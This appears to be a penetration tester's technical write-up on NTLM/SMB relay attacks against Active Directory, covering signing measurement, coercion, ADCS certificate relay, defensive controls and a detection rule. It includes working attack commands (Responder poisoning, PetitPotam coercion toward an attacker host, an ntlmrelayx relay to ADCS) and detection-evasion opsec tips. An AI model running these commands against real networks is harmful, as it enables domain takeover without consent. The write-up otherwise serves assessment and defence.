# SMB Relay: acting as a user without ever holding a password

NTLM relay is the highest signal-to-noise primitive in post-initial-access work. One poisoning listener, one relay target with signing disabled, and you act as a user without ever touching a credential -- no cracking rig, no lockouts, and a fraction of the log noise that gets an engagement cut short. My thesis after a decade of internal engagements across AD estates at telecom scale: relay succeeds not because networks are badly configured in general, but because signing posture, coercion surface, and identity trust are all per-host facts that nobody can actually answer at domain scale -- and the gap between what the client believes and what the hosts enforce is where the entire attack lives.

## The validity radius: a mental model

Every credential has what I call a validity radius -- the set of endpoints that will accept it -- and the radius is decided by binding configuration, not by cryptography. An NTLM authentication is mathematically valid at every NTLM-speaking endpoint in the forest; SMB signing, LDAP channel binding, and Extended Protection for Authentication exist only to shrink the radius down to the connection the credential was born on. This model does real explanatory work. It explains why "we have strong passwords" is an answer to the wrong question: a 25-character password has an enormous cracking cost and an unchanged validity radius. It explains why hardening is per-host and never finished: each of 40,000 endpoints either enforces its binding or does not, and the radius of the whole forest is set by the largest radius any single endpoint grants. It also explains attack economics: the attacker's entire job is radius arbitrage -- capture an authentication with a wide radius, present it where the radius reaches. When a client asks why one exempted print server matters, I answer in these terms: that host is the forest's radius, because radius is a maximum, not an average.

## The authentication, down to the bytes

NTLM authentication is a three-message challenge-response over the target protocol (SMB session setup, or HTTP Negotiate): NEGOTIATE_MESSAGE (type 1), CHALLENGE_MESSAGE (type 2), AUTHENTICATE_MESSAGE (type 3). The type-2 message carries an 8-byte server challenge; the type-3 message answers with NTLMv2 response blobs computed from the user's NT hash, the challenge, and a client blob containing a timestamp.

The property relay exploits is structural: the response is computed over the challenge the SERVER chose, so any party who proxies the exchange verbatim can carry the authentication to a different server -- the client authenticates to one endpoint, the attacker replays the same three messages at another. The kill condition is also structural: NTLMv2 has no channel binding of its own; SMB signing, LDAP signing plus channel binding tokens, and Extended Protection for Authentication (EPA) are the mechanisms that bind the authentication to the connection it was meant for. Everything in this field reduces to one question asked per endpoint: which of those bindings are actually enforced here? The interception listener is one flag:

```bash
responder -I eth0 --disable-ess   # LLMNR/NBT-NS/mDNS poisoner, answers only, no WPAD surprises
```

The deeper point: NTLM is a credential that is valid wherever it is presented, and the network's per-host binding configuration is the only thing that decides where that is.

## Signing posture is measured, not declared

The textbook kill condition for SMB relay is SMB signing required everywhere, and every client tells me they have that GPO. What I find when I measure: signing is a per-host negotiated property, and estates that "require" it almost always carry exemptions. Legacy scanner appliances, print servers, OS builds that predate the policy, and GPO mislinks have produced relayable workstation ranges on most internal engagements I have carried out -- on one large telco LAN, three exempted OUs for legacy devices propagated to hundreds of ordinary workstations through a mislinked GPO. The methodology point is simple: enumerate signing requirements per host from measurement -- a scripted negotiation check across the subnet ranges, or the client's own host-configuration export -- and build the relay target list from the answer, not from the GPO's intent:

```bash
nxc smb 10.10.20.0/24 --gen-relay-list relay-targets.txt
# emits hosts where SMB signing is NOT required -- the honest relay target list
```

"is signing enforced?" is a question the client cannot honestly answer -- and that unmeasured assumption is the finding regardless of whether my relay lands.

## The operator decision path

The first fork comes the moment Responder has captured an NTLMv2 hash, and it is the fork that wastes the most operator time in this field. Tempting option: run it through hashcat, because cracking is the workflow everyone knows. Wrong turn, usually -- the arithmetic is unforgiving. A random 14-character password carries roughly 84 bits of entropy; at a strong rig rate of about 2 billion NTLMv2 guesses per second, full keyspace is over 10 million years. Even a dictionary passphrase of four common words plus a suffix, call it 10^14 candidates, is 100,000 seconds -- over a day of rig time with uncertain yield. The same authentication, relayed, takes seconds and produces live authorization, not a maybe-password. The right decision rule: relay first against the measured target list, crack only what cannot be relayed. Fork two: target selection. Tempting option: relay to whatever answers, starting with the nearest workstation, because it proves the concept fastest. Wrong turn -- relaying a domain user onto a machine they already authenticate to is a demo, not a finding, and clients correctly discount it. The right move is mapping target value first: ADCS enrollment endpoints, Tier-0 hosts, delegation primitives. Fork three, the opsec fork: poison the whole /16 to maximize capture rate, or scope to agreed segments? Broad poisoning looks efficient and is the wrong turn on any monitored estate -- LLMNR/NBT-NS answer storms are a signature SOC teams watch for, and getting the engagement terminated on day two buys nothing. Coercion of designated test hosts is quieter and more deliberate: one RPC call makes one chosen machine authenticate to me, on my schedule, in my window.

## Coercion is what makes relay a chain, not a lottery

Passive LLMNR/NBT-NS poisoning waits for a user to mistype a host, and mature SOCs monitor exactly those broadcasts, so the passive opener lights up a dashboard in minutes. The deliberate version is coercion: make a chosen host authenticate to me. PetitPotam (CVE-2021-36942) coerced machine authentication via MS-EFSRPC's `EfsRpcOpenFileRaw` and became the canonical path to pointing a domain controller at an ADCS relay; Print Spooler coercion via MS-RPRN's `RemoteFindFirstPrinterChangeNotification`, and DFSCoerce-style abuse of DFS operations, extend the same idea. Coercion plus relay to ADCS web enrollment yields a certificate for the coerced machine account -- domain authentication material -- and the chain converts unauthenticated network position into a domain foothold:
```bash
# coercion: DC authenticates to attacker host (lab-verified target, agreed window)
python3 petitpotam.py -d corp.local attacker-host@80/cert.corp.local 10.0.0.11
# relay to ADCS with NTLM relay support compiled in; ask for a machine certificate
python3 ntlmrelayx.py -t https://10.0.0.5/certsrv/certfnsh.asp --adcs --template DomainController -smb2support
```

On the defense side, the structural dampers are known: EPA on the IIS enrollment endpoints, Kerberos-only authentication, and NTLM blocking. The assessment question is whether the hardening was actually applied and whether the coercion endpoints remain reachable from user segments. Any RPC endpoint that will make a machine authenticate on request is a relay primitive; exploitability is about what on the network accepts the coerced authentication without signing or channel binding.

## The dampers and where they leak

The controls that actually kill relay are enumerable: SMB signing required (not merely enabled) on all hosts, LDAP signing and channel binding enforced on the directory (the CVE-2017-8563 hardening era, still incompletely deployed), EPA on ADCS enrollment interfaces, Kerberos preference, and ideally NTLM blocked outright via policy.

IPv6 adds a twist I use regularly: Windows hosts answer rogue DHCPv6 and IPv6 DNS answers (mitm6's technique) even where IPv4 defenses are tuned, and the attacker's resolver then sees the DNS authentication traffic, widening the relay surface in estates that treated IPv6 as not-yet-production. Even where signing blocks SMB relay, HTTP and LDAPS endpoints without the same protections remain relay targets -- which is why relay assessment is an endpoint-inventory exercise as much as a poisoning exercise. The priority table I assess against:

| Endpoint | Binding controls | Typical field state | Relay viability |
|---|---|---|---|
| SMB (445) | signing required? | mostly required, exemption tails | dead where required, alive on exemptions |
| LDAP (389) | signing + CBT | signing off or unset on legacy DCs | viable pre-hardening |
| LDAPS (636) | channel binding (CVE-2017-8563 fixes) | often left "never" on the forest CBT setting | viable if CBT never |
| ADCS web enrollment | EPA / Kerberos | EPA absent on a large fraction | the critical chain |
| HTTP services (proxy auth, SCOM) | Negotiate with EPA | rarely enforced | viable, underrated |

## Opsec and cost accounting

Relay work is unusually cheap on noise -- if you keep it short -- and every step has a nameable cost. Poisoning is the loudest opener: every LLMNR/NBT-NS answer I send is visible to monitoring built for exactly that event, so cost is measured in SOC attention, and the mitigation is scoping answers to agreed subnets. Coercion is the quiet step: one RPC request to one host, no broadcast traffic at all -- its cost is a single line in RPC/server logs that only host-based baselining would flag. The relay itself costs one failed-or-successful authentication per target, which is indistinguishable from a legitimate logon in most telemetry. The loudest step in the whole chain is the ADCS relay: certificate issuance writes to the CA's own audit log, and a machine certificate issued to a host that never requested one is the artifact that survives even after my listener is gone. Cost accounting in reverse -- what the DEFENDER's controls cost: enforcing LDAP signing fleet-wide historically broke legacy binds and applications, which is exactly why CVE-2017-8563-era hardening stalled at "phased," and why each phase boundary is a radius still open. My engagement rule: capture, relay, prove authorization, stop -- the chain exists to demonstrate radius, not to hold it.

## Failure modes: how the chain tells you it died

Every step fails legibly if you read the right signal. Poisoning fails as silence: no captures after thirty minutes means either no-name-collision traffic or a monitoring box answering faster than I am -- the wrong recovery is broadening to every subnet in the site (noise spike, engagement risk); the right one is coercion, which removes the waiting entirely. Coercion fails quietly: PetitPotam returns success-shaped output but no authentication arrives -- usually a patched `EfsRpcOpenFileRaw` or an RPC filter; the operator's wrong move is retrying louder against other DCs, the right one is switching coercion families and checking whether the target patched the specific RPC method. The relay fails with STATUS_ACCESS_DENIED (0xC0000022) on SMB: that is signing required, not a bug -- the wrong recovery is hammering the target (each attempt is a 4776 failure), the right one is moving down the measured target list. The ADCS relay fails with a 401 or an enrollment page that renders but rejects: channel binding or EPA is enforced there, and the finding flips from "critical chain" to "EPA correctly deployed" -- which is a positive result for the client. The most dangerous failure is the false negative: a relay target list built from a scan during a maintenance window when hosts were rebooting into default state. Hosts come back up enforcing signing, your list is stale, and you conclude "no relay surface." The recovery is re-scanning targets immediately before the relay window, always.

## Opsec for the operator and the SOC that watches

The defender telemetry that catches this class, in the identifiers I actually build detections on: Windows Security event 5807 (clients blocked because they are not on the DC's IP calculated list), 4624 logons type 3 with NTLM where the source host is not a known proxy of that identity, 4776 NTLM validation failures in bursts from one source (relay retries), and the coercion signatures themselves -- EFSRPC or spooler spikes from a single host. The single highest-yield control is the boring one: LDAP signing and channel binding enforced fleet-wide and verified by measurement, because it kills the ADCS-to-domain chain. And the honest detection gap: LLMNR/NBT-NS poisoning alerts tell you somebody ran Responder, not that a relay landed -- the landed relay looks like legitimate NTLM logons from the wrong place, which only per-identity source baselines can flag.

One pattern that repeats: every client I have asked could produce their "signing required" GPO within minutes, and none could tell me which hosts it did not apply to. On the estate where the mislinked OU propagated to six hundred workstations, the GPO link was broken during a 2019 restructuring and every audit since had read the GPO, not the hosts. Measurement found it in forty minutes. Documents answer questions about documents; only hosts answer questions about hosts.

**NTLM relay is not a network misconfiguration -- it is the default behavior of a protocol the estate never finished measuring.**

## The dialectic: the strongest defense is NTLM elimination -- and it dies by a thousand service dependencies

Every expert agrees NTLM should die, and every large estate keeps it because one legacy appliance, one un-upgraded service account flow, or one vendor's management tool still requires it. The elimination project is not a migration; it is an inventory with a body count -- each dependency either migrated, wrapped, or named as the reason the protocol survives another quarter. The attacker's position is patient: one relay-able authentication point reconstructs the whole chain. Can the residual NTLM be made relay-safe? Partially: signing everywhere, SMB client hardening, EPA on everything that supports it, channel binding on LDAP. But each hardening measure has its own version floor and its own dependency excuse, so the hardening matrix decays the same way the elimination plan does. The honest posture: treat every remaining NTLM endpoint as a named, dated risk with an owner, and re-derive the relay surface each quarter -- the surface moves with every patch cycle, and the attacker only needs the one endpoint that regressed. The question that keeps the program alive: if NTLM died today, what breaks? Anyone who cannot answer that list is not defending against relay; they are hoping.

## End-to-end trace: one coerced authentication from RPC call to issued certificate

Follow the chain and each damper it meets. (1) Foothold -- the attacker holds a domain account on an interior host; the coercion tools enumerate reachable targets and pick one whose signing posture was measured (not assumed) to be weak. (2) Coercion -- a crafted call makes the target's SYSTEM context authenticate to the attacker's listener; the authentication carries the machine account's credentials, which is the whole prize. (3) The damper check -- SMB signing on the target would break the relay at this instant; the measured posture said disabled, and the measurement was right. (4) Relay -- the listener forwards the authentication to its chosen sink; LDAP signing not required on the DC means the relay authenticates as the machine account, and ACL enumeration happens in the same session. (5) Escalation -- RBCD is configured on a machine account the relayed identity controls, and a certificate is requested through the same relayed session; the attacker now holds persistent access that survives the original foothold's demise. (6) The missed signals -- the coercion produced one anomalous authentication pattern, the relay produced one LDAP session with unusual ACL-write activity, and the certificate request produced one template use that no baseline expected; none of it was correlated, so each signal died alone. (7) The damper that would have worked -- any one of: require signing on the target, require signing on LDAP, restrict the certificate template's enrollment rights. The trace's lesson: the chain is six steps and any damper breaks it, but dampers are measured, not declared.

## Actor tiers on the same weakness

A commodity operator runs the public toolchain at defaults against whatever coerces; patching status and default signing postures stop most of it, and their noise is enormous. A competent operator measures first -- signing, EPA, template rights -- and builds the chain around the measured gaps; they are stopped only by actual dampers, never by assumed ones. A state-tier adversary achieves the same relay-to-certificate outcome more quietly with a stolen session or a delegated credential; their existence is the argument for certificate-template governance over any single protocol fix. The tier structure dictates investment: patch discipline for tier one, measured dampers for tier two, template governance for tier three.

## Detection artifact: coercion-pattern telemetry

```text
# detection_rule: coercion-pattern authentication telemetry
# intent: catch relay chains at the authentication, before escalation
DATA:      4624/4625 (or Kerberos equivalents), with logon type, source,
           authentication package; plus DC LDAP/SMB session logs
MODEL-A:   machine/computer account authenticating from a host where it
           has no documented relationship -> P2 (coercion signature)
MODEL-B:   NTLM authentication to a DC or LDAP endpoint at all -> P3 hunt
           lead (protocol should be dead; every use is a finding)
MODEL-C:   authentication followed within 10m by ACL write or RBCD
           attribute change by the same identity -> P1 (relay-to-escalate)
SUPPRESS:  documented backup/monitoring NTLM flows with owners and expiry
HUNT:      monthly review of MODEL-B population; the list is the real
           NTLM dependency inventory the elimination project needs
```

MODEL-B doubles as telemetry and as the elimination project's data source, which is why it earns its noise.

## What I would hunt next

Two threads. First: signing-posture drift measurement -- the measured matrix from this file decays with every patch cycle, so a quarterly automated re-measurement (authenticated, gentle, ticketed) would keep the relay surface honest; most estates measure once and assume forever. Second: certificate-request baseline per template -- which identities request which templates at what volume is small data with high signal, and MODEL-C generalizes: authentication immediately followed by any enrollment is the chain's signature regardless of protocol details. Both are measurement discipline in a domain drowning in folklore, which is the condition this file was written to correct.

## Proof of concept

`v5-poc/smb-relay-notes-poc.py` builds the honest relay target list: one anonymous SMB2 NEGOTIATE per host you list, read-back of the negotiated dialect and whether the server REQUIRES signing. No authentication, no relay, no poisoning -- it is the per-host measurement the whole file argues nobody can answer at domain scale, and it stops exactly where a relay would begin. `--selftest` verifies the request bytes and parses a canned response. Against the lab's two Samba targets:

```
$ python smb-relay-notes-poc.py 127.0.0.1 --port 4445     # open target
127.0.0.1       dialect=0x0300  signing enabled but NOT required (relay viable)
$ python smb-relay-notes-poc.py 127.0.0.1 --port 4446     # hardened twin
127.0.0.1       dialect=0x0300  signing REQUIRED (relay dead here)
```

The dialect shown is whatever your build negotiates highest; the posture column is the finding. Two containers from the same image, one variable, and the contrast is the measurement discipline in one command.

## The lab

`v5-lab/smb-relay-notes-lab.yml` runs two Samba containers -- one `server signing = Disabled`, one `server signing = required` -- plus the setup one-liners to create their configs. Up in minutes, probed with the POC, cleaned up with one compose down.

---

**Hasan Adibara** -- Pentest Team Lead (MTN Irancell), Red Team Operations, Web & Network Penetration Testing. PTES / OWASP / MITRE ATT&CK.
